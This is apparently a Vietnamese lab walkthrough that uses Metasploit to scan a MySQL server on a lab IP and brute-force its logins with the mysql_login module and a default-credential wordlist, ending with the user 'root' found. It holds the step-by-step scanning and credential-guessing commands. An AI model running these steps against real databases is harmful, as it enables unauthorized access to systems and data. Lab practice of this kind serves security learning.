---
title: LAB D3 - Analyze lỗ hổng MYSQL Reconnaissance
date: 2021-06-17
category: LEGAL-HACKING
excerpt: Search mysql type:auxiliary
cover: /images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-52.png
draft: false
---
Msfdb init

Msfconsole -q

Services -p 3306

Search mysql type:auxiliary

Use auxiliary/scanner/MySQL\_version

Set RHOSTS 10.0.2.4

run

Search MySQL type: auxiliary

Use auxiliary/scanner/mysql\_login

Options

Thực hành thôi.

┌──(root💀kali)-\[~\]

└─# msfdb init  

\[i\] Database already started

\[i\] The database appears to be already configured, skipping initialization

┌──(root💀kali)-\[~\]

└─# msfconsole -q

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-51.png)

Khởi chạy msf database và msfconsole

Scan port sql 3306

sf6 > services -p 3306

msf6 > search mysql type:auxiliary

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-52.png)

msf6 > use auxiliary/scanner/mysql/mysql\_version

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-53.png)

chúng ta dùng mysql\_login để khai thác.

 msf6 auxiliary(scanner/mysql/mysql\_version) > use auxiliary/scanner/mysql/mysql\_login

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-54.png)

Chúng ta khai thác login cần có wordlist user nên chúng download về.

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-55.png)

https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/mysql-betterdefaultpasslist.txt

chúng ta copy nội dung ra và tạo file txt có tên là mysqlpass.txt, dán nội dung vào

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-56.png)

Save lại  Desktop  cho tiện dùng.

Sau khi có file user rồi chúng ta set user\_file vào.

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-57.png)

Run đợi kết quả.

![](/images/lab-d3-analyze-lo-hong-mysql-reconnaissance-anh-58.png)

Kết quả user là:root
